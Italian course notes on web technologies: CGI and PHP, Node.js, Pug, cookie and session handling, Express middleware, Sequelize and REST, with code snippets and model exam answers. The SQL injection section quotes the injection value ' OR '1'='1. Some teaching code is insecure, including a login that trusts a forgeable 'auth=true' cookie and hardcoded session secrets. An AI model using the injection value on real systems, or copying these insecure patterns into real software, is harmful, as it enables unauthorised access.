L'oggetto Response espone `ok`, `status`, `headers` e i metodi del body (`json/text/blob`). Il body si consuma una sola volta: una volta letto, non si può rileggere se non con `clone()` prima del consumo.

```js
let response = await fetch("./example.json");
console.log(response.headers.get('Content-Type'));
if (response.ok) { /* richiesta riuscita */ } else { /* errore */ }
```

```js
let response = await fetch("https://catfact.ninja/fact");
if (response.ok) {
  let fact = await response.json(); // corpo interpretato come JSON
}
```

**Domanda tipica:** Perché il body di una Response si consuma una sola volta e come si rilegge? Risposta: i metodi json/text/blob consumano il body; per rileggerlo serve clone() prima del consumo.

### Storage: cookie vs localStorage vs sessionStorage

I tre meccanismi di storage hanno scope diversi. I cookie vengono inviati a ogni richiesta al server e hanno scadenza e attributi di sicurezza (HttpOnly/Secure/SameSite). `localStorage` persiste per origin e sopravvive alla chiusura del browser. `sessionStorage` è legato alla singola tab e svanisce alla chiusura.

```js
document.cookie = `name=${name}; max-age=10`; // scade dopo 10 secondi
```

**Domanda tipica:** Confronta cookie, localStorage e sessionStorage per scadenza, scope e invio alle richieste. Risposta: i cookie viaggiano a ogni richiesta con scadenza/attributi; localStorage persiste per origin; sessionStorage per tab.

### AbortController

`AbortController` fornisce un `signal` da passare a fetch o a un listener: chiamare `abort()` sul controller scatena l'abort, interrompendo la richiesta o la registrazione.

### Serializzazione in fetch

Il body di una fetch può essere stringa, JSON o FormData. Per inviare JSON bisogna serializzare con `JSON.stringify` e dichiarare l'header `Content-Type: application/json`.

### Gestione errori async

Gli errori delle promise async si gestiscono con `try/catch` attorno all'`await`. Senza gestore, un reject non catturato produce un'unhandled rejection.

## Lezione 12 — Web statico e dinamico, CGI, PHP

### Web statico vs dinamico

Un sito statico serve a tutti gli utenti gli stessi file preesistenti (HTML/CSS/JS). Un sito dinamico genera la risposta al volo sul server, usando database, sessioni e personalizzazione per utente.

**Domanda tipica:** Definisci web statico e dinamico e fai un esempio per ciascuno. Risposta: statico = file identici per tutti; dinamico = risposta generata al volo (DB, sessioni, personalizzazione).

### Limiti del web statico

Il web statico ha tre limiti che motivano il server-side: nessun contenuto per-utente, nessuna persistenza lato server e aggiornamenti che richiedono un redeploy.

**Domanda tipica:** Quali sono i limiti del web statico che motivano il server-side? Risposta: nessun contenuto per-utente, nessuna persistenza lato server, aggiornamenti con redeploy.

### Linguaggi scripting server-side

PHP, ASP e JSP sono linguaggi server-side: il server esegue il codice e restituisce HTML al client, che vede solo markup, mai il sorgente del programma.

**Domanda tipica:** Come fa un linguaggio server-side come PHP a produrre HTML e cosa vede il client? Risposta: il server esegue il codice e restituisce HTML; il client vede solo markup, mai il sorgente.

### CGI: meccanismo

CGI (Common Gateway Interface) è il meccanismo storico: per ogni richiesta il server avvia un processo nuovo che legge i dati da stdin e scrive la risposta su stdout; parametri e metodo della richiesta arrivano via variabili d'ambiente (es. `QUERY_STRING`, `REQUEST_METHOD`).

**Domanda tipica:** Descrivi come CGI passa dati e risposta tra server e script, e perché è costoso. Risposta: un processo nuovo per ogni richiesta → overhead di fork/exec.

### Limiti di CGI

Un processo per richiesta rende CGI lento ad alto traffico, e non c'è riusabilità di stato tra richieste. Per questo nascono fastCGI e PHP-FPM, che riusano processi/worker.

**Domanda tipica:** Perché CGI è costoso ad alto traffico e cosa introducono fastCGI/PHP-FPM? Risposta: un processo per richiesta = overhead di fork/exec; i fast path riusano processi/worker.

### PHP delimitatori

Il codice PHP vive tra i tag `<?php ... ?>`; tutto ciò che sta fuori dai tag è testo puro e viene stampato così com'è. Per emettere output si usa `echo`.

```php
<title><?php echo "Hello PHP" ?></title>
<?php $array = ["Hello", "PHP"] ?>
<ul>
    <?php foreach($array as $item): ?>
        <li><?= $item ?></li>
    <?php endforeach; ?>
</ul>
```

**Domanda tipica:** Dove va il codice PHP e come si stampa output? Risposta: codice tra <?php ... ?>; tutto il resto è testo puro; echo per stampare.

### `$_GET` vs `$_POST`

`$_GET` legge i parametri dall'URL: sono visibili, limitati di lunghezza e adatti a letture. `$_POST` legge dal body della richiesta: può essere maggiore e adatto a scritture e dati sensibili.

**Domanda tipica:** Quando usare $_GET e quando $_POST, e perché GET è meno sicuro? Risposta: GET espone i dati nell'URL (log, cronologia, limited); POST nel body, per scritture/dati sensibili.

### NGINX + PHP-FPM

In uno stack moderno NGINX fa da reverse proxy e serve i file statici, mentre passa le richieste PHP a PHP-FPM, che esegue lo script. La separazione dei ruoli dà scalabilità: ogni componente può essere scalato indipendentemente.

**Domanda tipica:** Che ruolo hanno NGINX e PHP-FPM in uno stack e perché si separano? Risposta: NGINX serve i statici e fa da reverse proxy; PHP-FPM esegue gli script PHP; separazione dei ruoli e scalabilità.

### Costo della duplicazione

I siti grandi generano versioni duplicate delle pagine (nell'esempio del corso ~60M pagine, ~9TB): è il motivo per cui servono caching e CDN.

### Richiamo Promise/fetch

Il lato client dinamico usa fetch e Promise per chiamare API senza ricaricare la pagina:

```js
let promise = new Promise((resolve, reject) => {
    // l'executor chiama resolve(value) o reject(new Error(...))
});
promise.finally(() => { /* eseguita quando la promise si settle */ });
promise.then(
    (result) => { /* successo */ },
    (error) => { /* errore: error.message */ });
```

```js
async function f(){
    let response = await fetch("./example.json");
    response.headers.get('Content-Type');   // un singolo header
    for(let [key, value] of response.headers){ /* iterazione */ }
    let status = response.status;           // codice di stato
    if(response.ok){ /* richiesta riuscita */ }
    let fact = await response.json();       // corpo come JSON
}
```

### Esempio CGI in shell

Un script CGI in shell legge `QUERY_STRING` e stampa l'header `Content-Type` seguito dal body:

```bash
#!/bin/bash
echo "Content-type: text/html; charset=utf-8"
echo ""
echo "<h1>Hello CGI!</h1>"
date +"%d/%m/%Y at %H:%M:%S"
```

## Lezione 13 — Node.js

Cominciamo dal fondamento. Node.js è un runtime JavaScript multi-piattaforma e event-driven, costruito sopra il motore V8 di Chrome: la sua caratteristica più importante è che esegue JavaScript anche fuori dal browser. È un concetto di alta priorità, perché è il presupposto di tutto il resto del corso.

**Domanda tipica:** "Cos'è Node.js e cosa lo distingue dal browser?" Risposta: Node è un runtime open-source che esegue JS fuori dal browser, basato sul motore V8 di Chrome; espone API proprie (fs, http, event loop) assenti nel browser; la motivazione è usare lo stesso linguaggio su client e server con I/O non bloccante; il limite è che non ha DOM, né window né document.

Conviene tenera a mente una distinzione: Node ≠ JS ≠ browser. Il browser è un interprete JS che gira dentro la pagina; Node è un interprete JS che gira sul sistema operativo con API sue (fs, http).

Il secondo pilastro è l'architettura single-thread con event loop: ogni richiesta arriva in una coda, viene processata e il risultato viene scritto nella coda di risposta. Anche questo è di alta priorità. A confronto, un server multi-threaded come Apache o NGINX assegna a ogni richiesta un thread proprio, con gestione bloccante e il costo di un thread per request; Node invece usa un solo thread più una coda di eventi, con I/O asincrono non bloccante. Il caso limite è noto: un task CPU-bound pesante blocca l'event loop, quindi non va fatta computation intensa dentro il loop.

**Domanda tipica:** "Confronta un server multi-threaded (es. Apache) con Node.js." Risposta: nel multi-thread c'è un thread per richiesta, gestione bloccante, context-switch e memoria per thread; Node è single-thread con event loop e non-blocking I/O, per cui una richiesta non blocca le altre; Node è adatto a carichi I/O-heavy (molte connessioni concurrenti, poche CPU), Apache a lavoro per-request pesante; il limite di Node è che i task CPU-bound saturano il loop.

Sotto il tetto di Node c'è npm, il package manager che gestisce le dipendenze dentro la cartella `node_modules`. Un esempio banale di uso di una dipendenza installata è:

```js
import cowsay from 'cowsay';
console.log(cowsay.think({ text: 'Hello Web Tech!' }));
```

Il file che descrive il progetto è il `package.json`: contiene metadata, dipendenze e script. I campi chiave sono `main` (entry point), `type` (`commonjs`/`module`) e `scripts`. È di alta priorità.

**Domanda tipica:** "A cosa serve package.json e quali campi sono essenziali?" Risposta: è il manifest del progetto Node con nome, versione, dipendenze (`dependencies`/`devDependencies`) e script; i campi essenziali sono `main` = entry point, `type` = modulo CommonJS o ESModule, `scripts` = comandi riutilizzabili (start/test); la motivazione è che rende il progetto riproducibile e avviabile con un solo comando (`npm start`); il caso limite è che senza `main`/entry esplicito Node usa `index.js`. Ecco un esempio completo:

```json
{
  "name": "hello-web-technologies",
  "version": "0.0.1",
  "main": "app.js",
  "type": "module",
  "scripts": { "start": "node app.js" },
  "dependencies": { "cowsay": "^1.5.0" }
}
```

Le dipendenze installate finiscono in `node_modules`, una cartella locale al progetto con tutte le dipendenze, annidata (cioè le dipendenze delle dipendenze). Anche questo è di alta priorità.

**Domanda tipica:** "Perché node_modules è locale al progetto e non va su git?" Risposta: ogni progetto ha il proprio albero di dipendenze, quindi isolation tra progetti; non si committa perché è enorme e riproducibile da package.json + lockfile (`npm install`); la motivazione è versioning riproducibile e repo leggero; il limite è che senza lockfile le versioni transitive possono divergere.

Per servire pagine si usa l'http server nativo: `http.createServer((req,res)=>...)` più `listen(port)`, con request/response objects nativi e senza framework.

```js
import http from 'http';
const PORT = 3000;
http.createServer(function(request, response) {
  response.writeHead(200, { 'Content-Type': 'text/html' });
  response.write('<!DOCTYPE html><html><body><h1>Hello Web Tech</h1></body></html>');
  response.end();
}).listen(PORT);
```

Per il debug in VS Code le azioni sono: attach al processo, breakpoint, step over/into/out, watch e call stack. Infine, in sviluppo si usa nodemon, che riavvia automaticamente il server a ogni cambio file.

## Lezione 14 — Esercizi e progetto

Questa lezione è vuota di teoria: contiene solo (1) esercizi d'esame e (2) la traccia progetto per l'a.a. 2026/2027. Non ci sono concetti da comprimere.

## Lezione 15 — Web app con Node.js (Node puro)

Senza framework si scrive il routing a mano: si definiscono router per path e per method, e tocca a te gestire il 404 (path sconosciuto) e il 405 (metodo non consentito). Si parte creando il server e ascoltando l'evento `request`:

```js
import http from 'http';
const PORT = 3000;
let server = http.createServer();
server.listen(PORT);
server.on('request', handleRequest);
```

Dentro l'handler si smista per URL, con uno switch che cade nel 404 di default:

```js
function handleRequest(request, response) {
  switch (request.url) {
    case "/":
      renderHomepage(request, response);
      break;
    case "/todo":
      handleTodoListRequest(request, response);
      break;
    default:
      handleError(request, response, 404, "Web page not found");
  }
}
```

E per il metodo si usa un secondo switch che cade nel 405 di default:

```js
switch (request.method) {
  case "GET":
    handleTodoListRequestGet(request, response);
    break;
  case "POST":
    handleTodoListRequestPost(request, response);
    break;
  default:
    handleError(request, response, 405, "Unsupported method");
}
```

I file statici si servono leggendo il file da disco e mandandolo con il corretto `Content-Type`, ricavato dall'estensione (estensione → MIME):

```js
case "/css/bootstrap.css":
  fs.readFile('./static/css/bootstrap.css', function (err, data) {
    response.writeHead(200, {'Content-Type': 'text/css'});
    response.end(data, 'utf-8');
  });
  break;
```

Il template engine è Pug: produce HTML parametrico con `#{locals}`, `if` ed `each`. È a copertura totale. Si renderizza un file così:

```js
import pug from "pug";
let html = pug.renderFile("./templates/basic_example.pug");
```

Un template base è:

```text
doctype html
html(lang="en")
  head
    title Hello Pug!
  body
    h1(class="foo") First Pug template
    p This is our first Pug template!
```

La composizione avviene con `include`, che innesta un template, e con `extends` + `block`, che danno un layout con slot sostituibili. Un file che include due partial:

```text
//- index.pug
doctype html
html
  include partials/head.pug
  body
    h1 Hello Pug!
    include partials/footer.pug
```

Il layout di base con i suoi block:

```text
//- base-layout.pug
body
  block heading
    h1 Pug Inheritance
  block content
  block footer
    footer This is the default footer.
```

E il child che estende il layout e riempie gli slot:

```text
extends ./base-layout.pug
block content
  p The actual content of the homepage.
block footer
  footer This is a specialized footer.
```

I locals si passano al render e si leggono con `#{}`:

```js
let html = pug.renderFile("./locals.pug", {
  "product": { "name": "Samsung S24", "description": "Smartphone" }
});
```

```text
h1 #{product.name.toUpperCase()}
p Description: #{product.description}
```

Le condizioni si scrivono con `if`/`else if`/`else`:

```text
if !user
  a(href="/login") Please, authenticate yourself.
else if user.isAdmin
  p At your command, #{user.name}
else
  p Welcome back, #{user.name}
```

E la iterazione con `each`, che ha anche un ramo `else` per la lista vuota:

```text
ul
  each item in items
    li #{item.name} - € #{item.price.toFixed(2)}
  else
    li No pizza is available at the moment!
```

Il body di una richiesta arriva come stream: si raccolgono gli eventi `data` (chunk) e `end` (fine) su `stream.Readable`, poi si decodifica `application/x-www-form-urlencoded` con `decodeURIComponent` e sostituendo `+` con spazio. Il caso limite è che con chunk multipli si accumula in buffer fino a `end`. Un form che produce quel tipo di body:

```text
form(action="/todo" method="POST")
  label(for="todo") To-do Item
  input(type="text" id="todo" name="todo" required)
  button(type="submit") Save To-do
```

La raccolta asincrona dello stream:

```js
function parseRequestBody(request) {
  return new Promise((resolve, reject) => {
    let body = [];
    request
      .on('data', chunk => { body.push(chunk); })
      .on('end', () => {
        body = Buffer.concat(body).toString();
        resolve(parseRequestBodyString(body));
      });
  });
}
```

E la decodifica della stringa form-urlencoded:

```js
function parseRequestBodyString(body) {
  let data = {};
  for (let slice of body.split("&")) {
    let [paramName, paramValue] = slice.split("=");
    paramName = decodeURIComponent(paramName.replace(/\+/g, " "));
    paramValue = decodeURIComponent(paramValue.replace(/\+/g, " "));
    data[paramName] = paramValue;
  }
  return data;
}
```

## Lezione 16 — Sessioni in Node.js

Il punto di partenza è che HTTP è stateless: ogni request è indipendente e il server non ricorda le precedenti, quindi lo stato (il login) va portato dal client. Ci sono due approcci: cookie e sessione web. È di alta priorità.

**Domanda tipica:** "Perché HTTP è stateless e come si gestisce lo stato?" Risposta: ogni richiesta è indipendente e il server non ricorda le precedenti; lo stato (es. login) va ri-portato dal client a ogni richiesta; ci sono due strategie, cookie (stato nel client, id univoco + Set-Cookie) o sessione web (stato sul server, client tiene solo l'id); la motivazione è che senza un portatore di stato non si distingue un utente dall'altro tra una richiesta e l'altra.

Con l'approccio a cookie il server genera un id univoco, lo manda al client con `Set-Cookie: id; Max-Age=...`, il client lo rimanda a ogni richiesta e il server verifica l'id. Il `Max-Age` è la durata; se è assente o 0 il cookie è di sessione e muore alla chiusura. Dopo un login valido si risponde con 302 e i cookie:

```js
if (isAuthenticated) {
  response.writeHead(302, {
    "Location": "/",
    "Set-Cookie": [
      `auth=true; max-age=${60*60}`,
      `username=${user.username}; max-age=${60*60}`
    ]
  });
  response.end();
}
```

E la verifica all'ingresso-legge i cookie:

```js
function checkUserAuthentication(request) {
  let cookies = parseCookies(request);
  if (cookies.auth) return [true, cookies.username];
  return [false, undefined];
}
```

Il parse dei cookie si fa a mano, splitando l'header `Cookie` su `;` e `=` e costruendo un object:

```js
function parseCookies(request) {
  const list = {};
  const header = request.headers?.cookie;
  header?.split(';').forEach(cookie => {
    const [name, ...rest] = cookie.split('=');
    list[name?.trim()] = decodeURIComponent(rest.join('=').trim());
  });
  return list;
}
```

I cookie hanno limiti: circa 4096 byte per cookie e circa 20–50 cookie per dominio, quindi non ci si mette dati grossi, solo un id.

La sessione web (RFC 6265) tiene lo stato sul server, in memoria, in una `Map` keyed da id, mentre il client tiene solo l'id. Si realizza con una classe `Session` con `get/set/destroy`. Il vantaggio rispetto al cookie puro è che i dati grandi stanno lato server e la revoca è immediata. Il flusso di un diagramma di sequenza è:

```mermaid
sequenceDiagram
  participant UA as User A
  participant UB as User B
  participant S as Application Server
  UA->>S: POST /login usr=john pwd=pass
  S-->>UA: 200 OK Set-Cookie: SID=ahs37
  UA->>S: GET /todos Cookie: SID=ahs37
  S-->>UA: 200 OK con la lista di todo di john
  UB->>S: GET /todos
  S-->>UB: Redirect alla pagina di login
```

La classe Session con lo store a Map:

```js
class Session {
  constructor() { this.sessionStore = new Map(); }
  createSession() {
    let sessionId = this.generateNewSessionId();
    this.sessionStore.set(sessionId, new Map());
    return sessionId;
  }
  storeSessionData(sessionId, key, value) {
    return this.getSessionById(sessionId)?.set(key, value);
  }
}
```

E il login che crea la sessione e manda l'id come cookie:

```js
if (isAuthenticated) {
  let sessionId = session.createSession();
  session.storeSessionData(sessionId, "username", user.username);
  session.storeSessionData(sessionId, "auth", true);
  response.writeHead(302, {
    "Location": "/",
    "Set-Cookie": [`sessionId=${sessionId}; max-age=${60*60}`]
  });
  response.end();
}
```

Alternative al cookie: l'URL rewriting mette l'id di sessione nell'URL (`/cart?id=...`), utile quando i cookie sono bloccati, ma con lo svantaggio del leak via share/log; gli hidden form fields mettono l'id in `<input type=hidden>`, ma valgono solo per POST e si perdono con un link.

Il JWT è un token firmato della forma header.payload.signature: la firma garantisce integrità e autenticità, non cifratura. È di alta priorità.

**Domanda tipica:** "Cosa garantisce la firma di un JWT?" Risposta: il JWT è header.payload.signature, firmato con chiave (HMAC o RSA); la firma garantisce integrità (payload non manomesso) e autenticità (emesso da chi possiede la chiave); NON garantisce segretezza, perché il payload è solo base64url e leggibile da chiunque; la motivazione è che per dati sensibili serve cifratura (JWE) o payload minimo.

Il CSRF è un attacco in cui un sito malevolo induce il browser a inviare una richiesta con il cookie di sessione già allegato. È di alta priorità. Le difese sono: token CSRF per-request, cookie SameSite e verifica dell'origin.

**Domanda tipica:** "Cos'è CSRF e come si previene?" Risposta: è un attacco che sfrutta il fatto che il browser allega automaticamente i cookie alla richiesta; l'attaccante fa partire una richiesta verso il sito target mentre l'utente è autenticato; le difese sono token CSRF unicus per sessione/form, attributo SameSite e controllo Origin/Referer; la motivazione è che il cookie viaggia da solo, quindi serve un segreto che l'attaccante non conosce.

Il logout globale invalida l'id di sessione sul server (destroy) per tutte le richieste successive. È di alta priorità.

**Domanda tipica:** "Come implementi un logout globale?" Risposta: il logout è lato server, distrugci la sessione (Map.delete id) e mandi `Set-Cookie` con Max-Age=0 per rimuoverlo; così gli id rubati o scaduti non sono più validi; la motivazione è che HTTP è stateless e l'unica revoca reale è lato server; il limite è che se usi solo cookie firmati senza stato la revoca richiede blacklist o short expiry.

## Lezione 17 — Web Frameworks: Express

Una prima distinzione è tra libreria e framework. In una libreria sei tu a chiamare il codice (controllo tuo); in un framework è il framework a chiamare te (inversione). È di alta priorità.

**Domanda tipica:** "Differenza tra libreria e framework?" Risposta: la libreria è codice riutilizzabile che TU invochi puntualmente; il framework è uno scheletro che controlla il flusso e invoca il tuo codice (hooks/callback); il principio è l'Inversion of Control, la "Hollywood law" (non chiamare gli estranei, chiamano loro te); la motivazione è che il framework dà struttura (routing, middleware) ma limita le scelte.

Poi c'è la coppia opinionated vs unopinionated: un framework opinionated impone convenzioni e struttura (Rails, Django), uno unopinionated ti lascia decidere (Express, Node puro). È di alta priorità.

**Domanda tipica:** "Cos'è un framework opinionated?" Risposta: opinionated imposta struttura, convenzioni e scelte obbligatorie; il vantaggio è coerenza, onboarding e meno decisioni; lo svantaggio è la rigidità, perché devi adattarti alle sue regole; il contrasto è che unopinionated (Express) dà solo primitive (routing, middleware) e ti fai la struttura da solo.

Il routing di Express si scrive con `app.METHOD(path, handler)`, con path letterali, regex o param `:id`, e handler della forma `(req,res,next)`. È di alta priorità. `app.route(path).get().post()` è una catena di più method sullo stesso path, e `express.Router()` è un router modulare montato con `app.use`.

**Domanda tipica:** "Come definisci rotte con parametri in Express?" Risposta: si usa `app.get('/users/:id', handler)` con il param in `req.params.id`; si supportano anche regex e `app.route` per più verb sullo stesso path; la motivazione è un routing dichiarativo e modulare via `Router`; il limite è che l'ordine delle rotte conta e la prima che matcha vince. Le prime righe di un'app Express:

```js
import express from "express";
const app = express(); // crea un'applicazione Express
app.get('/', (req, res) => { res.send('Hello World!'); });
app.listen(3000);
```

Due method sullo stesso path:

```js
app.get("/hello", (req, res) => { res.send("Hello"); });
app.post("/hello", (req, res) => { res.send("Hello Post"); });
```

Un path letterale e una regex che matcha più varianti:

```js
app.get("/webtech", (req, res) => { res.send("Web Technologies!"); });
// corrisponde a /webtech, /wirelesstech, /whatever-tech, ...
app.get(/^\w.*tech$/, (req, res) => { res.send("Regex!"); });
```

Parametri nell'URL:

```js
// GET /student/42/exams/TecWeb
app.get("/student/:student_id/exams/:exam_name",
    (req, res) => { res.send(req.params); }
); // {"student_id":"42","exam_name":"TecWeb"}
```

Una catena di handler:

```js
let f1 = function (req, res, next) { console.log("f1"); next(); };
app.get("/handlers", [f1, f2, f3], (req, res) => {
    res.send("Done with all handlers");
});
```

`app.route` per più method sullo stesso path:

```js
app.route('/book')
    .get((req, res) => { res.send('Get a random book'); })
    .post((req, res) => { res.send('Add a book'); })
    .delete((req, res) => { res.send('Delete a book'); });
```

E un router modulare montato su un path:

```js
// router.js
export const router = express.Router();
router.get("/echo/:value", (req, res) => { res.send(req.params.value); });
// index.js
app.use("/custom", echoRouter);
```

Gli oggetti response espongono i metodi `send`, `json`, `status`, `redirect`, `cookie`, `download`, `type` (a copertura totale), con forme come `res.redirect(302, url)`, `res.cookie(name,val,{maxAge})` e `res.status(n).json(...)`. Si può anche impostare un view engine e passing di locals alla vista:

```js
app.set("view engine", "pug");
app.get("/example", (req, res) => {
    res.locals.items = [{name: "Web tech.", grade: "A+"}];
    res.render("example"); // items è disponibile nella vista
});
```

Il middleware è una funzione `(req,res,next)` registrata con `app.use`, eseguita in ordine; `next()` passa al successivo, altrimenti la richiesta si ferma. È di alta priorità. L'ordine coincide con l'ordine di registrazione, e un middleware che non chiama `next` blocca la catena.

**Domanda tipica:** "Cos'è un middleware in Express e perché l'ordine conta?" Risposta: il middleware è una funzione (req,res,next) nella catena di elaborazione; si registra con app.use e gira in ordine di registrazione; deve chiamare next() per passare, altrimenti chiude la richiesta; la motivazione dell'ordine è che static/logger vanno prima delle rotte e l'error-handler per ultimo, e un middleware mal posizionato non vede le richieste giuste. Un middleware che aggiunge un timestamp:

```js
export function addTimestamp(req, res, next) {
    req.timestamp = new Date();
    next();
}
app.use(addTimestamp); // monta il middleware sul path "/"
app.get('/', (req, res) => { res.send(`Ts: ${req.timestamp}`); });
```

La gestione degli errori distingue i casi sync (thrown auto-catturato) e async (devi passare `next(err)`); Express 5 gestisce le promise rejection. L'error handler è una funzione a 4 parametri `(err,req,res,next)` registrata in coda. È di alta priorità.

**Domanda tipica:** "Come si definisce un error middleware in Express?" Risposta: è una funzione con 4 parametri (err, req, res, next), a differenza dei middleware a 3; si registra alla FINE della catena con app.use; negli handler async devi propagate con next(err), altrimenti Express non lo vede; la motivazione è che il numero di parametri è il discriminatore che fa recognize Express come error handler. Un handler async che inoltra l'errore:

```js
app.get('/readfile', (req, res, next) => {
    fs.readFile('/file-does-not-exist', (err, data) => {
        if (err) next(err); // passa l'errore a Express
        else res.send(data);
    });
});
```

Un handler async che lascia che Express 5 catturi la rejection:

```js
app.get('/user/:id', async (req, res) => {
    const user = await getUserById(req.params.id);
    res.send(user);
});
```

E l'error handler a 4 parametri in coda:

```js
app.use((err, req, res, next) => {
    console.error(err.stack);
    res.status(500).send('Something broke!');
});
```

Tra i middleware built-in c'è `express.static(dir)` per i file statici, `express.json()`/`express.urlencoded()` per parsare il body, più `express.session()` e cookie-parser. È di alta priorità.

**Domanda tipica:** "A cosa servono express.static e express.json?" Risposta: express.static(dir) serve i file della cartella dir come risorse statiche (con Content-Type corretto); express.json() popola req.body parsando il JSON in ingresso; la motivazione è che evitano il parsing manuale della Lezione 15; l'ordine vuole che si montino prima delle rotte che li usano. static montato in root e su un path virtuale:

```js
app.use(express.static("public")); // montato nella root "/"
app.use("/static", express.static("public")); // path virtuale "/static"
```

E il middleware di sessione con un contatore in `req.session`:

```js
app.use(session({ secret: "s3cr37", resave: false, saveUninitialized: false }));
app.get("/session-counter", (req, res) => {
    if (!req.session.count) { req.session.count = 1; } // dati in req.session
    else { req.session.count = req.session.count + 1; }
});
```

I flash messages di `connect-flash` sono messaggi che sopravvivono a un redirect (one-shot), ad esempio dopo login/logout:

```js
app.get("/redirect", (req, res) => {
    req.flash("info", "You have been redirected."); // salva
    res.redirect("/showflash");
});
app.get("/showflash", (req, res) => {
    let infos = req.flash("info"); // consuma i messaggi con chiave "info"
});
```

## Lezione 18 — Web app con Express (ORM, progetto)

Un ORM come Sequelize mappa tabelle e record su oggetti/classi JS: tu scrivi JS e l'ORM genera SQL. È di alta priorità. I modelli si definiscono con `define`/`init`; `sync()` crea le tabelle, `force:true` le ricrea e `alter` le adegua. Il CRUD è `create`, `findAll`, `findByPk`, `update`, `destroy`. Le Associazioni sono `hasOne`, `belongsTo`, `hasMany`, `belongsToMany`, con la FK gestita automaticamente. L'inizializzazione della connessione:

```js
import { Sequelize } from "sequelize";
const database = new Sequelize("sqlite:mydb.sqlite");
await database.authenticate();
```

La definizione di un modello:

```js
const User = database.define('User', {
  firstName: { type: DataTypes.STRING, allowNull: false },
  age: { type: DataTypes.INTEGER }, // allowNull default: true
  id: { type: DataTypes.INTEGER, primaryKey: true, autoIncrement: true }
});
```

E la creazione di un record:

```js
let riff = await User.create({ name: "Riff Raff", age: 26 });
```

**Domanda tipica:** "Cos'è un ORM e quali benefici/difetti ha?" Risposta: l'ORM è un ponte object-relational che mappa tabelle↔classi e genera SQL; i pro sono meno SQL a mano, portabilità e approccio model-centric; i contro sono overhead, SQL meno ottimizzabile e leaky abstraction per query complesse; la motivazione è che conviene su CRUD standard e meno su codice performance-critical.

La SQL injection è un input non sanito dentro la stringa SQL che altera la query; l'ORM con prepared statements la previene. È di alta priorità.

**Domanda tipica:** "Cos'è la SQL injection e come la si previene?" Risposta: è un attacco che inietta SQL via input utente (es. `' OR '1'='1`); si previene con parametri bind/prepared statements (che l'ORM usa) e mai con concatenazione; la motivazione è che i parametri sono dati, non codice; in più si valida l'input e si applica il principio di minimo privilegio sul DB.

BOLA (Broken Object Level Authorization) è l'accesso a un oggetto senza verificarne la proprietà (es. `/orders/7` di un altro utente). È di alta priorità. Il fix è che in ogni handler si controlla che l'oggetto appartenga all'utente autenticato.

**Domanda tipica:** "Cos'è BOLA e come lo previeni?" Risposta: è l'assenza di authorize per oggetto, cioè manca il controllo che la risorsa appartenga al caller; l'esempio è GET /orders/:id di un altro utente; si previene verificando l'ownership (id utente della riga == utente di sessione) prima di rispondere; la motivazione è che l'autenticazione da sola non basta, serve autorizzazione a livello oggetto.

Sul piano organizzativo, la struttura delle cartelle separa models / routes / views / public / config (a copertura totale), e la config usa `.env` + dotenv per tenere segreti e porta fuori dal codice, caricati in `process.env`. L'ordine dei middleware in una to-do app è static → json/urlencoded → session → auth → rotte → error handler:

```js
app.set("view engine", "pug");
app.use(morgan('dev'));
app.use(express.static("public"));
app.use(express.urlencoded({ extended: false }));
app.use(session({ secret: 'fu-tzu the great master', resave: false,
  saveUninitialized: false, cookie: { maxAge: 10*60*1000 } }));
```

Infine `enforceAuthentication` è il middleware che blocca le rotte protette se manca la sessione, redirigendo al login:

```js
export function enforceAuthentication(req, res, next) {
  if (!req?.session?.isAuthenticated) {
    req.flash("error", "You must be logged in to access this feature.");
    res.redirect("/auth");
  } else { next(); }
}
```
## Lezione 19 — REST API

### Architettura a due componenti [COPERTURA]

Nelle applicazioni web classiche il server è al centro di tutto: si occupa dei dati (tramite l'ORM), della business logic (rotte, controller, middleware, sessioni) e della presentazione (template). Il browser, dal canto suo, riceve HTML dinamico che col tempo evolve verso HTML sempre più statico. Questa architettura però mostra i suoi limiti quando i clienti non sono più browser: le app mobile, per esempio, devono **parserare** l'HTML ricevuto, il che rende il trasferimento **inefficiente** (si scaricano dati superflui) e non **robusto** (la minima modifica all'HTML rompe l'estrazione). Da qui il trend attuale: separare **Backend** (dati + business logic) e **Frontend** (UI: app nativa o SPA JavaScript), due componenti che comunicano via Internet.

### API e REST [ALTA PRIORITÀ]

Un'**API** è l'insieme delle modalità con cui i programmi comunicano tra loro. In passato si sono susseguite molte alternative — socket TCP/UDP, CORBA, Java RMI, SOAP — ma erano poco interoperabili: ogni API imponeva un protocollo nuovo da imparare (n API = n protocolli). Il corso fa quindi la scelta di usare direttamente i protocolli del web, cioè HTTP.

**REST** non è uno standard né un protocollo: è uno **stile architettonale**, un insieme di principi per usare gli standard del web nelle API, basato su HTTP e URI. Il suo pregio è offrire un'interfaccia comune e consistente, ed è lo stile prevalente per le web API.

**Domanda tipica:** «Che tipo di protocollo usa REST e perché non un protocollo dedicato?» — REST non è un protocollo ma uno stile architettonale costruito sopra HTTP/HTTPS; un protocollo manuale su TCP/UDP o architetture come CORBA/RMI/SOAP reinventano il web e uccidono l'interoperabilità, perché ogni API richiederebbe un protocollo nuovo da imparare.

### Fondamenti REST [ALTA PRIORITÀ]

In REST ogni risorsa ha un'**URI unica**. Per «risorsa» si intende qualsiasi cosa abbastanza importante da essere referenziata come cosa a sé; tipicamente, ma non necessariamente, oggetti di dominio persistenti. Le risorse si recuperano e si manipolano con i verbi HTTP, e le API REST sono **stateless**: il server non conserva sessioni, il che migliora la scalabilità. Lo stato dell'applicazione vive sul client, lo stato della risorsa sul server, e i due stati si trasferiscono tramite rappresentazioni (JSON, XML), ad esempio:

```json
{ "todos": [
  { "todo": "Learn REST", "done": false },
  { "todo": "Learn JavaScript", "done": true }
] }
```

**Domanda tipica:** «REST è stateless: che cosa significa e che vantaggio ha?» — Significa che non esiste nessuna sessione lato server: ogni richiesta contiene tutto il contesto necessario e il server non conserva stato tra richieste. Il vantaggio è una scalabilità migliore e il caching naturale delle risposte.

### Verbi HTTP su risorse [ALTA PRIORITÀ]

Le operazioni CRUD si modellano così: `GET /todos` restituisce la lista; `GET /todos/<ID>` la singola risorsa; `POST /todos` crea una nuova risorsa con i dati nel body; `PUT /todos/<ID>` sostituisce o crea la risorsa con quell'ID; `DELETE /todos/<ID>` la elimina.

**Domanda tipica:** «Come si modellano le operazioni CRUD su una collezione?» — GET legge, POST crea (sul collettore), PUT sostituisce/crea (sull'item con ID), DELETE elimina (sull'item con ID); il body trasporta la rappresentazione JSON.

### Risorse nidificate [ALTA PRIORITÀ]

Le risorse possono avere una gerarchia tra loro (company → dipartimenti → impiegati): si tratta di **nested resources**, espresse con URI come `GET /sellers/{id}/reviews`. La regola da rispettare è che ogni risorsa debba avere **una sola URI**.

